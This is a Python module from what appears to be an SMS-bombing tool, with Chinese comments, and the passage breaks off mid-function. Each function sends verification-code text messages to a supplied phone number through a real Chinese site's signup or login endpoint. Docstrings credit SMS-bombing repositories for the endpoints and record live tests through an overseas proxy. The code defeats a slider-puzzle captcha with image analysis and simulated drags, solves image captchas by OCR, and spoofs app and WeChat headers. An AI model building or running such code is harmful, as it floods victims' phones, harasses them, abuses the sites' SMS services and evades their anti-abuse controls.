# -*- coding: utf-8 -*-
"""站点函数框架（原函数已于 2026-12-23 并入 site15.py，本文件只留框架）。

新增站点往这里加：签名 func(tab, browser, phone, dry_run=True)，
写好后把函数名加进文件末尾 FUNCTIONS，main.py 自动认。
- dry_run=True 只检查关键元素，不点发送
- 真实运行 tab.listen 抓发码接口响应，交给 common.judge_success 判定
"""
import json
import time

from common import logger, mask_phone


def _find(tab, *selectors, timeout=5):
    for sel in selectors:
        try:
            ele = tab.ele(sel, timeout=timeout)
        except Exception:
            ele = None
        if ele:
            return ele
    return None


def _click(tab, ele):
    try:
        ele.click()
    except Exception:
        try:
            ele.click(by_js=True)
        except Exception:
            pass


def _capture(tab, target, click_fn, name, phone, timeout=12):
    """点发送 -> 抓 target 响应 -> 返回响应体字符串（抓不到返回 None）。"""
    tab.listen.start(targets=target)
    try:
        click_fn()
        pkt = tab.listen.wait(timeout=timeout)
    except Exception as e:
        logger.info(f'{name}失败：点击/监听异常 {e}')
        return None
    finally:
        tab.listen.stop()
    if not pkt:
        logger.info(f'{name}失败：未抓到 {target} 响应')
        return None
    try:
        body = pkt.response.body
    except Exception as e:
        logger.info(f'{name}失败：响应体读取失败 {e}')
        return None
    logger.info(f'----{name}{mask_phone(phone)}----：{body}')
    return body



def _zzy_hole(bg, mk):
    """tncode canvas：用拼图块所在 y 带算列梯度峰值，定位缺口 x。

    bg/mk 是 numpy 图（bg 为 BGR，mk 为 BGRA）。返回 (拖动距离, 调试信息)。
    """
    import cv2
    import numpy as np

    ys, xs = np.where(mk[:, :, 3] > 200)
    if not len(xs):
        return None, '拼图块为空'
    x0, y0, x1, y1 = int(xs.min()), int(ys.min()), int(xs.max()), int(ys.max())
    gray = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY).astype(np.float32)
    band = gray[y0:y1 + 1, :]
    ecol = np.abs(cv2.Sobel(band, cv2.CV_32F, 1, 0, ksize=3)).mean(axis=0)
    lo = x0 + (x1 - x0) + 5          # 跳过拼图块自身，避免把块边缘当缺口
    ecol[:lo] = 0
    ecol[-3:] = 0
    best = int(np.argmax(ecol))
    return float(best - x0), f'piece_x={x0} band={y0}-{y1} hole={best}'


def zzycn(tab, browser, phone, dry_run=True):
    """中资源 zzy.cn（2026-12-23 实测）：https://www.zzy.cn/member/user_register.html

    老式 ASP 注册页，字段：`#regusername_t` 账号 / `#userpass1_t` 密码 / `#rchname_t` 姓名 /
    `#mobile_t` 手机号 / `#yzm_t` 图形码 / `#email_t` 邮箱，发码按钮是 **「短信获取」**（旁边还有「语音获取」）。

    点「短信获取」先弹 **tncode 拼图**（canvas 版：`.tncode_canvas_bg` + `.tncode_canvas_mark`
    + `.slide_block`），过法：
      1. 页面内 `toDataURL` 取两张 canvas（别用独立 requests 拉图，会换一张、跟会话对不上）
      2. 取 mark 图 alpha>200 的包围盒 = 拼图块位置，用它的 y 带在 bg 上做列梯度峰值 → 缺口 x
      3. 拖动距离 = 缺口x - 拼图块x，拖 `.slide_block`
      4. `check.php?tn_r=<拖动量>` 回 `ok` 即通过
    通过后站点自己发码：
      `GET /member/send_checknum.html?type=1&send_type=0&mobile=<手机号>&token=...&_=1`
      -> `0|发送成功，验证码5分钟内有效，只能使用一次！`
    """
    import base64
    import random

    import cv2
    import numpy as np

    tab.run_cdp('Emulation.setDeviceMetricsOverride', width=1440, height=1000,
                deviceScaleFactor=1, mobile=False)
    tab.get('https://www.zzy.cn/member/user_register.html', timeout=40)
    tel = None
    for _ in range(20):
        time.sleep(1)
        tel = _find(tab, 'css=#mobile_t', timeout=2)
        if tel:
            break
    if not tel:
        logger.info('中资源失败：没找到手机号输入框')
        return None
    try:
        tel.input(phone)
    except Exception:
        try:
            tel.clear()
            tel.input(phone)
        except Exception:
            pass
    time.sleep(0.8)
    if dry_run:
        logger.info('中资源 dry-run 通过')
        return None

    click_send = ("var es=[].slice.call(document.querySelectorAll('button,a,span,div,input'))"
                  ".filter(function(e){return (e.innerText||e.value||'').trim()==='短信获取';});"
                  "if(es.length){es[0].click();return true;}return false;")
    grab = ("var bg=document.querySelector('.tncode_canvas_bg');"
            "var mk=document.querySelector('.tncode_canvas_mark');"
            "if(!bg||!mk)return null;"
            "return {bg:bg.toDataURL('image/png').split(',')[1],"
            "mk:mk.toDataURL('image/png').split(',')[1]};")

    for attempt in range(1, 5):
        try:
            if attempt == 1:
                if not tab.run_js(click_send):
                    logger.info('中资源失败：没找到「短信获取」')
                    return None
            else:
                tab.run_js("var r=document.querySelector('.tncode_refresh');if(r)r.click();")
            time.sleep(5)
            d = tab.run_js(grab)
            if not d:
                logger.info(f'中资源第{attempt}次：拼图 canvas 没出来')
                continue
            bg = cv2.imdecode(np.frombuffer(base64.b64decode(d['bg']), np.uint8), cv2.IMREAD_COLOR)
            mk = cv2.imdecode(np.frombuffer(base64.b64decode(d['mk']), np.uint8), cv2.IMREAD_UNCHANGED)
            dist, info = _zzy_hole(bg, mk)
            if dist is None:
                logger.info(f'中资源第{attempt}次：{info}')
                continue
            logger.info(f'中资源第{attempt}次：{info} 拖动={dist:.0f}px')
            sb = tab.run_js("""
            var e=document.querySelector('.slide_block');
            if(!e)return null;var r=e.getBoundingClientRect();
            return [Math.round(r.x+r.width/2), Math.round(r.y+r.height/2)];
            """)
            if not sb:
                logger.info(f'中资源第{attempt}次：没找到滑块')
                continue

            tab.listen.start(targets='send_checknum')
            tab.actions.move_to((int(sb[0]), int(sb[1])))
            tab.actions.hold()
            time.sleep(0.25)
            moved = 0.0
            for i in range(1, 35):
                tgt = dist * i / 34.0
                dx = tgt - moved
                moved = tgt
                tab.actions.move(dx, random.uniform(-0.3, 0.3), duration=0.02)
                time.sleep(0.012)
            time.sleep(0.35)
            tab.actions.release()

            pkt = None
            try:
                pkt = tab.listen.wait(timeout=14)
            except Exception:
                pkt = None
            finally:
                try:
                    tab.listen.stop()
                except Exception:
                    pass
            if pkt:
                try:
                    body = pkt.response.body
                except Exception:
                    body = None
                if body:
                    logger.info(f'----中资源{mask_phone(phone)}----：{body}')
                    return body
            st = tab.run_js("var t=window.tncode;return t?(t._result?1:0):0;")
            logger.info(f'中资源第{attempt}次：没拿到发码响应（拼图 result={st}），换图重试')
        except Exception as e:
            logger.info(f'中资源第{attempt}次：异常 {type(e).__name__}: {e}')
            try:
                tab.actions.release()
            except Exception:
                pass
    logger.info('中资源失败：多次尝试没发出去')
    return None


_DZ_OCR = None


def _dz_ocr():
    """维库用的 ddddocr，进程内只加载一次。"""
    global _DZ_OCR
    if _DZ_OCR is None:
        import ddddocr
        _DZ_OCR = ddddocr.DdddOcr(show_ad=False)
    return _DZ_OCR


def dzsc(tab, browser, phone, dry_run=True):
    """维库电子市场网（2026-12-23 实测）：https://www.dzsc.com/member/reg.aspx

    纯 HTTP 的 ASP.NET 注册页（无第三方验证码 SDK）：
      `#mobile` 手机号 / `#chkcode` 图片码 / `#smscode` 短信码
    页面内联 JS：
      `$.ajax({url:'reg.aspx', data:{act:'check', mobile:tel, chkcode:chkcode, rnd:…}})`
      回 `1` 就是发送成功，图片码错回 `验证码出错!`

    图片码 `/VerifyImagev2.aspx?token=<32hex>`：**token 从注册页 HTML 里现取、且一次性**，
    第二次用同一个 token 拿到的就是 HTML 而不是图片了 —— 所以每轮都要重新 GET 注册页换 token。
    识别用 ddddocr（80×35，3~4 位小写字母），实测两轮内能中，函数里最多重试 6 轮。
    """
    import random
    import re

    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://www.dzsc.com/member/reg.aspx',
    })
    page_url = 'https://www.dzsc.com/member/reg.aspx'
    r = None
    for i in range(3):
        try:
            r = sess.get(page_url, timeout=(10, 25), verify=False)
            if r.status_code == 200:
                break
        except Exception as e:
            logger.info(f'维库：注册页第{i+1}次打不开 {type(e).__name__}')
            r = None
            time.sleep(3)
    if r is None or r.status_code != 200:
        logger.info('维库失败：注册页多次打不开（云端可能被墙/超时）')
        return None
    if dry_run:
        logger.info('维库 dry-run 通过（注册页可访问）')
        return None

    try:
        ocr = _dz_ocr()
    except Exception as e:
        logger.info(f'维库失败：ddddocr 异常 {type(e).__name__}: {e}')
        return None

    for attempt in range(1, 7):
        try:
            page = sess.get(page_url, timeout=(10, 20), verify=False)
            m = re.search(r'/VerifyImagev2\.aspx\?token=([0-9a-f]+)', page.text or '')
            if not m:
                logger.info(f'维库第{attempt}次：页面里没取到 token')
                continue
            img = sess.get(f'https://www.dzsc.com/VerifyImagev2.aspx?token={m.group(1)}', timeout=(10, 20))
            if 'image' not in (img.headers.get('Content-Type') or ''):
                logger.info(f'维库第{attempt}次：没拿到图片码')
                continue
            code = ocr.classification(img.content)
            if not code or len(code) < 2:
                logger.info(f'维库第{attempt}次：识别为空 {code!r}')
                continue
            resp = sess.get(page_url, timeout=(10, 25), params={
                'act': 'check', 'mobile': phone, 'chkcode': code,
                'rnd': random.random() * 1000000,
            })
            txt = (resp.text or '').strip()
            if txt == '1' or '发送成功' in txt:
                logger.info(f'----维库{mask_phone(phone)}----：{txt[:60]}')
                return txt
            logger.info(f'维库第{attempt}次：ocr={code} 回 {txt[:60]}')
        except Exception as e:
            logger.info(f'维库第{attempt}次：异常 {type(e).__name__}: {e}')
    logger.info('维库失败：多轮尝试没发出去')
    return None


def shippingchina(tab, browser, phone, dry_run=True):
    """中国国际海运网（2026-12-24 实测）：https://www.shippingchina.com/office/signup/business.html

    企业会员注册页，老式 PHP 站，**没有第三方验证码**（无图形码/无滑块）：
      字段：登录账号 / 密码 / 确认密码 / 真实姓名 / 手机号 `#mobile` /
      验证码 `#signup` / 邮箱 / 公司名称 / 公司介绍 / 公司地址 / 公司电话

    点「获取验证码」`#sendmobile` 的内联 JS 是两段纯 GET：
      `GET /office/signup/checkmobile.html?mobile=<手机号>` → "1" = 号码已注册；空 = 未注册
      `GET /office/signup/sendsms.html?mobile=<手机号>&uv_r=` → "1" = 「今天注册已经超过次数！」
                                                                "0" = 已下发（站点只在 1 时报错）
    整条链路纯 HTTP，不需要浏览器/图形码/滑块。

    海外可达性：走 127.0.0.1:7897（新加坡出口 175.41.165.21）GET 注册页 200（Apache，IP 106.75.48.107），
    发码域名同域，故海外可达。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://www.shippingchina.com/office/signup/business.html',
    })
    page = 'https://www.shippingchina.com/office/signup/business.html'
    try:
        r = sess.get(page, timeout=(8, 20), verify=False)
    except Exception as e:
        logger.info(f'海运网失败：注册页打不开 {type(e).__name__}')
        return None
    if r.status_code != 200:
        logger.info(f'海运网失败：注册页 {r.status_code}')
        return None
    if dry_run:
        logger.info('海运网 dry-run 通过（注册页可访问）')
        return None

    try:
        chk = sess.get('https://www.shippingchina.com/office/signup/checkmobile.html',
                       params={'mobile': phone}, timeout=(8, 20), verify=False)
        ct = (chk.text or '').strip()
        if ct == '1':
            logger.info('海运网：该手机号已被注册过，跳过')
            return None
        logger.info(f'海运网 checkmobile 回 {ct!r}')
    except Exception as e:
        logger.info(f'海运网 checkmobile 异常 {type(e).__name__}: {e}')

    try:
        r2 = sess.get('https://www.shippingchina.com/office/signup/sendsms.html',
                      params={'mobile': phone, 'uv_r': ''}, timeout=(8, 20), verify=False)
    except Exception as e:
        logger.info(f'海运网失败：sendsms 请求异常 {type(e).__name__}: {e}')
        return None
    body = (r2.text or '').strip()
    logger.info(f'----海运网{mask_phone(phone)}----：sendsms 回 {body[:80]!r}')
    if body == '1':
        logger.info('海运网：站点回「今天注册已经超过次数！」，本次未发送')
        return None
    if body == '0':
        return 'sendsms=0（站点只在 1 时报超过次数，0 即已下发）'
    return body or None


_TMS_OCR = None


def _tms_ocr():
    """TMS 用的 ddddocr，进程内只加载一次。"""
    global _TMS_OCR
    if _TMS_OCR is None:
        import ddddocr
        _TMS_OCR = ddddocr.DdddOcr(show_ad=False)
    return _TMS_OCR


def tmsbuk(tab, browser, phone, dry_run=True):
    """TMS 差旅管理系统（2026-12-24 实测）：https://tms.buk.cn/register

    前端 Vue SPA（开源 qms），注册流程：
      1. 手机号 `#regMobile` + 图形码 `#regCode`（图 `GET /api/v1/captcha`，120×40 JPEG）
      2. 点「发送验证码」→ `POST /api/v1/auth/register/send-code`，form: mobileNo / captchaValue
         → `{"code":0,"data":null,"message":"成功"}`，页面显示「验证码已发送」
      3. 之后才填 smsCode / username / password / 企业名称 / 联系人 等

    整条发码链路纯 HTTP 可复现（本函数即纯 HTTP，不用浏览器）：
      GET  /register                    → 拿页面
      GET  /api/v1/captcha?x=<rand>     → 图形码 JPEG
      ddddocr 识别 → POST send-code
    图形码读错时 code != 0，换一张重试即可（不会发短信）。
    海外可达性：走新加坡代理 GET /register 200；2026-12-24 实测发送成功。
    """
    import random

    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://tms.buk.cn/register',
        'Origin': 'https://tms.buk.cn',
    })
    try:
        r = sess.get('https://tms.buk.cn/register', timeout=(8, 20), verify=False)
    except Exception as e:
        logger.info(f'TMS失败：注册页打不开 {type(e).__name__}')
        return None
    if r.status_code != 200:
        logger.info(f'TMS失败：注册页 {r.status_code}')
        return None
    if dry_run:
        logger.info('TMS dry-run 通过（注册页可访问）')
        return None

    try:
        ocr = _tms_ocr()
    except Exception as e:
        logger.info(f'TMS失败：ddddocr 异常 {type(e).__name__}: {e}')
        return None

    for attempt in range(1, 5):
        try:
            img = sess.get('https://tms.buk.cn/api/v1/captcha',
                           params={'x': random.random()}, timeout=(8, 20), verify=False)
            if 'image' not in (img.headers.get('Content-Type') or ''):
                logger.info(f'TMS第{attempt}次：没拿到图形码')
                continue
            code = ocr.classification(img.content)
            if not code:
                logger.info(f'TMS第{attempt}次：识别为空')
                continue
            resp = sess.post('https://tms.buk.cn/api/v1/auth/register/send-code',
                             data={'mobileNo': phone, 'captchaValue': code},
                             timeout=(8, 20), verify=False)
            body = (resp.text or '').strip()
            logger.info(f'TMS第{attempt}次：ocr={code} 回 {body[:120]}')
            try:
                j = resp.json()
            except Exception:
                j = None
            if isinstance(j, dict) and j.get('code') == 0:
                logger.info(f'----TMS{mask_phone(phone)}----：{body[:160]}')
                return body
        except Exception as e:
            logger.info(f'TMS第{attempt}次：异常 {type(e).__name__}: {e}')
    logger.info('TMS失败：多轮尝试没发出去')
    return None


def sichuanair(tab, browser, phone, dry_run=True):
    """四川航空官网会员注册（2026-12-24 实测）：flights.sichuanair.com

    老式 Java/.do 服务端接口，纯 HTTP、无第三方验证码、无图形码：

      GET https://flights.sichuanair.com/3uair/ibe/profile/processSendSMSNew.do
          ?ConversationID=&smsType=REGISTER&mobilePhone=<手机号>&verkey=MOBILELOGIN
          Referer: https://flights.sichuanair.com/3uair/ibe/profile/createProfile.do
      → {"Success":"true"}                       （成功）
      → {"Success":"false","ErrorCode":"E-02-03-001","ErrorText":"request parameter is wrong"}
        （手机号不合法时；用 12345 验证过，说明 Success:true 是货真价实的发送成功）

    来源：GitHub 上 SMSBombing 项目的 api.json 明文端点清单（2022 年样本），
    2026-12-24 实测仍然可用；代理（新加坡出口）GET 首页 200 → 海外可达。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://flights.sichuanair.com/3uair/ibe/profile/createProfile.do',
    })
    url = 'https://flights.sichuanair.com/3uair/ibe/profile/processSendSMSNew.do'
    params = {'ConversationID': '', 'smsType': 'REGISTER',
              'mobilePhone': phone, 'verkey': 'MOBILELOGIN'}

    if dry_run:
        try:
            r = sess.get('https://flights.sichuanair.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('四川航空 dry-run 通过（首页可访问）')
            else:
                logger.info(f'四川航空 dry-run：首页 {r.status_code}')
        except Exception as e:
            logger.info(f'四川航空 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'四川航空失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----四川航空{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('Success', '')).lower() == 'true':
        return body
    if isinstance(j, dict):
        logger.info(f'四川航空：发送失败 {j.get("ErrorCode")} {j.get("ErrorText")}')
    return None


def wangxinyun(tab, browser, phone, dry_run=True):
    """网心云（2026-12-24 实测）：https://account-box.onethingpcs.com/xluser.core.login/v3/sendsms

    来自 GitHub「SMSBombing」仓库 api.json 的明文发码端点清单（2022 年样本），今天实测仍可用。
    App 的短信登录/注册发码 API，纯 HTTP POST JSON，无图形码、无第三方验证码：

      POST https://account-box.onethingpcs.com/xluser.core.login/v3/sendsms
      JSON: protocolVersion/sequenceNo/appid/... 等协议字段 + mobile=<手机号> + register="0"
      → 成功: {"blogresult":0,"errdesc":"操作成功[0]","error":"success",...}
      → 手机号非法: {"blogresult":"13","error":"请求参数非法","errorCode":"13",
                     "errorDesc":"身份信息已失效，请重新输入帐号密码[13]"}
         （用 12345 试过，说明 blogresult==0 是真发送成功，不是泛泛的 ok）

    海外可达：走新加坡代理 GET www.onethingcloud.com 200 / account-box 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    })
    url = 'https://account-box.onethingpcs.com/xluser.core.login/v3/sendsms'

    if dry_run:
        try:
            r = sess.get('https://www.onethingcloud.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('网心云 dry-run 通过（官网可访问）')
            else:
                logger.info(f'网心云 dry-run：官网 {r.status_code}')
        except Exception as e:
            logger.info(f'网心云 dry-run 异常 {type(e).__name__}')
        return None

    payload = {
        'protocolVersion': '301', 'sequenceNo': '1000001', 'platformVersion': '10',
        'isCompressed': '0', 'appid': '22017', 'clientVersion': '3.15.1',
        'peerID': '00000000000000000000000000000000',
        'appName': 'ANDROID-com.onethingcloud.android', 'sdkVersion': '204500',
        'devicesign': 'div101.095893e2bfa13a199f83691076c8bbb9ab0d01f75c929975048142c2fa38402b',
        'netWorkType': 'WIFI', 'providerName': 'NONE', 'deviceModel': 'M2102J2SC',
        'deviceName': 'Xiaomi M2102j2sc', 'OSVersion': '11', 'creditkey': '',
        'hl': 'zh-CN', 'mobile': phone, 'register': '0',
    }
    try:
        r = sess.post(url, json=payload, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'网心云失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----网心云{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('blogresult')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'网心云：发送失败 {j.get("blogresult")} {j.get("error")}')
    return None


def jd100(tab, browser, phone, dry_run=True):
    """简单一百 / 简单学习网（2026-12-24 实测）：https://jdapi.jd100.com/uc/v1/getSMSCode

    来自 GitHub `520Qiuyu/smsBoom` 的 `src/modules/sms-test-tool/endpoints.js`
    （173 条明文发码端点，源头 ilex7/sms-test-tool）里的 GET 接口，纯 HTTP、无图形码：

      GET https://jdapi.jd100.com/uc/v1/getSMSCode?account=<手机号>&sign_type=1&use_type=1
      → {"code":0,"message":"Success","data":"199****3978"}     成功（data 是打码后的手机号）
      → 非法号 12345: {"code":101000012,"message":"用户名不存在","data":"12345"}
        （用 12345 双测过：只有合法号才 Success，不是假成功）

    海外可达：新加坡代理 GET www.jd100.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json',
    })
    url = 'https://jdapi.jd100.com/uc/v1/getSMSCode'

    if dry_run:
        try:
            r = sess.get('https://www.jd100.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('简单学习网 dry-run 通过（官网可访问）')
            else:
                logger.info(f'简单学习网 dry-run：官网 {r.status_code}')
        except Exception as e:
            logger.info(f'简单学习网 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'account': phone, 'sign_type': 1, 'use_type': 1},
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'简单学习网失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----简单学习网{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'简单学习网：发送失败 {j.get("code")} {j.get("message")}')
    return None


def winechun(tab, browser, phone, dry_run=True):
    """轻醇跨境 / winechun（2026-12-24 实测）：https://www.winechun.com

    来自 GitHub `pudeng163/SMSBoom-Refactor` 合并清单（api.json / smstest_apis.json 等）
    里的 OpenCart 阿里云短信扩展发码接口，纯 HTTP、无图形码：

      POST https://www.winechun.com/index.php?route=extension/sms/aliyun/create_mobile_code
      form: telephone=<手机号>
      → {"success":"手机验证码发送成功，60秒后可以再次发送。"}   成功
      → 非法号 12345: {"error":"请输入正确的手机号码!"}           双测排除假成功

    海外可达：新加坡代理 GET www.winechun.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'X-Requested-With': 'XMLHttpRequest',
        'Referer': 'https://www.winechun.com/h5/login.php',
    })
    page = 'https://www.winechun.com/h5/login.php'
    url = 'https://www.winechun.com/index.php?route=extension/sms/aliyun/create_mobile_code'

    if dry_run:
        try:
            r = sess.get(page, timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('轻醇跨境 dry-run 通过（登录页可访问）')
            else:
                logger.info(f'轻醇跨境 dry-run：登录页 {r.status_code}')
        except Exception as e:
            logger.info(f'轻醇跨境 dry-run 异常 {type(e).__name__}')
        return None

    try:
        sess.get(page, timeout=(8, 20), verify=False)  # 先取 PHPSESSID 等 cookie
    except Exception:
        pass
    try:
        r = sess.post(url, data={'telephone': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'轻醇跨境失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----轻醇跨境{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('success'):
        return body
    if isinstance(j, dict):
        logger.info(f'轻醇跨境：发送失败 {j.get("error")}')
    return None


def bingchuan(tab, browser, phone, dry_run=True):
    """冰川网络（2026-12-24 实测）：https://login1.q1.com/Validate/SendMobileLoginCode

    来自 GitHub `Pochinki98/SMS-Bomber-web` 的 api.php（约 25 条明文发码端点）里的 GET 接口，
    纯 HTTP JSONP、无图形码：

      GET https://login1.q1.com/Validate/SendMobileLoginCode
          ?jsoncallback=jQuery1111039587384237433687_1627172292811&Phone=<手机号>&Captcha=&_=1627172292814
      → jQuery…({"e":1,"m":"短信验证码发送成功，请注意查收!"})      成功
      → 非法号 12345: jQuery…({"e":-1,"m":"您输入的手机号格式不正确！"})  双测通过

    海外可达：新加坡代理 GET www.q1.com 200。
    """
    import json
    import re

    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://login1.q1.com/',
    })
    url = 'https://login1.q1.com/Validate/SendMobileLoginCode'
    params = {'jsoncallback': 'jQuery1111039587384237433687_1627172292811',
              'Phone': phone, 'Captcha': '', '_': '1627172292814'}

    if dry_run:
        try:
            r = sess.get('https://www.q1.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('冰川网络 dry-run 通过（官网可访问）')
            else:
                logger.info(f'冰川网络 dry-run：官网 {r.status_code}')
        except Exception as e:
            logger.info(f'冰川网络 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'冰川网络失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----冰川网络{mask_phone(phone)}----：{body[:160]}')
    m = re.search(r'\{.*\}', body, re.S)
    try:
        j = json.loads(m.group(0)) if m else None
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('e')) == '1':
        return body
    if isinstance(j, dict):
        logger.info(f'冰川网络：发送失败 {j.get("e")} {j.get("m")}')
    return None


def guaguaiot(tab, browser, phone, dry_run=True):
    """呱呱物联（2026-12-24 实测）：https://ggxy.guaguaiot.com/ggxyapp/app/api/v1/auth/sms/code

    来自 GitHub `ZapcoMan/SMSBoom-Terminal-Lite` 的 interfaces_complete.json
    （2026-12-20 更新的 9 条「健康接口」清单，health cache 里 success_count 199）。
    纯 HTTP JSON、无图形码：

      POST https://ggxy.guaguaiot.com/ggxyapp/app/api/v1/auth/sms/code
      JSON: {"mobile":"<手机号>","smsType":1}
      → {"code":"00000","data":"","msg":"success","success":true}   成功
      → 非法号 12345: {"code":"A0400","data":null,"msg":"用户请求参数错误","success":false}
         （双测通过，非假成功）

    海外可达：新加坡代理 GET ggxy.guaguaiot.com 200 / www.guaguaiot.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; V2403A Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/134.0.6998.136 '
                       'Mobile Safari/537.36 XWEB/1340157 MMWEBSDK/20240404 MMWEBID/9375 '
                       'MicroMessenger/Lite Luggage/4.2.3 QQ/9.2.10.29070 NetType/WIFI '
                       'Language/zh_CN ABI/arm64 MiniProgramEnv/android'),
        'useplatform': 'mpWeixin',
        'appversion': '1.0.8',
        'appversioncode': '10009',
        'content-type': 'application/json',
        'Referer': 'https://servicewechat.com/wx48e0be861389021c/59/page-frame.html',
    })
    url = 'https://ggxy.guaguaiot.com/ggxyapp/app/api/v1/auth/sms/code'

    if dry_run:
        try:
            r = sess.get('https://www.guaguaiot.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('呱呱物联 dry-run 通过（官网可访问）')
            else:
                logger.info(f'呱呱物联 dry-run：官网 {r.status_code}')
        except Exception as e:
            logger.info(f'呱呱物联 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'mobile': phone, 'smsType': 1}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'呱呱物联失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----呱呱物联{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and (j.get('success') is True or str(j.get('code')) == '00000'):
        return body
    if isinstance(j, dict):
        logger.info(f'呱呱物联：发送失败 {j.get("code")} {j.get("msg")}')
    return None


def badianyike(tab, browser, phone, dry_run=True):
    """八点一课注册页（2026-12-24 实测）：https://badianyike.360qutu.com/api/sms/h5send

    来自 GitHub `pudeng163/SMSBoom-Refactor` 合并清单（api.json 等）里的注册发码接口，
    站点自己的注册页就是这套表单（手机号+验证码+密码），纯 HTTP form、无图形码：

      POST https://badianyike.360qutu.com/api/sms/h5send
      form: mobile=<手机号>&scene=1
      → {"code":"200","msg":"发送成功","data":{"back":1}}          成功
      → 非法号 12345: {"code":"200","msg":"手机号格式不符","data":{"back":0}}  双测通过

    海外可达：新加坡代理 GET badianyike.360qutu.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': 'https://badianyike.360qutu.com',
        'Referer': 'https://badianyike.360qutu.com/',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
    })
    url = 'https://badianyike.360qutu.com/api/sms/h5send'

    if dry_run:
        try:
            r = sess.get('https://badianyike.360qutu.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('八点一课 dry-run 通过（注册页可访问）')
            else:
                logger.info(f'八点一课 dry-run：注册页 {r.status_code}')
        except Exception as e:
            logger.info(f'八点一课 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone, 'scene': 1}, timeout=(8, 25), verify=False)
    except Exception as e:
